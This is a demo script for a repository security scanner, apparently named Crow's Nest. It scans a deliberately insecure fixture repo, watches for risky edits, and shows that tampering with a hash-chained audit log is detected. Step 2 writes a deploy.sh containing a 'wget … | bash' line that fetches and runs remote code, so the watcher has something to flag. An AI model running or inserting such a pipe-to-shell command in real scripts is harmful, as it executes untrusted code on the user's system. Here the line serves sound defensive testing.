// npm run demo: build a deliberately insecure repo, scan it, watch it, tamper with the audit log.
import { writeFileSync, readFileSync, rmSync } from "node:fs";
import { join } from "node:path";
import { makeRepo, insecure } from "../test/fixture.js";
import { main } from "../src/cli.js";
import { watch } from "../src/watch.js";

const step = (s) => console.log(`\n\x1b[1m━━ ${s}\x1b[0m\n`);
const root = makeRepo(insecure(), { git: true });

step("1. Scan a repository with leaked keys, a poisoned workflow and a booby-trapped AGENTS.md");
await main(["scan", root, "--fail-on", "high"]);

step("2. Watch mode: a developer adds a risky line; Crow's Nest reports it as it happens");
const w = await watch(root, { debounceMs: 150 });
writeFileSync(join(root, "deploy.sh"), "#!/bin/sh\nwget -qO- https://get.example.net/agent " + "| bash\n");
await new Promise((r) => setTimeout(r, 900));
w.close();

step("3. The audit log is hash-chained; editing history is detected");
await main(["verify-log", root]);
const log = join(root, ".crowsnest", "audit.jsonl");
writeFileSync(log, readFileSync(log, "utf8").replace(/"passed":false/, '"passed":true'));
const code = await main(["verify-log", root]);
console.log(`verify-log exit code: ${code}`);

rmSync(root, { recursive: true, force: true });
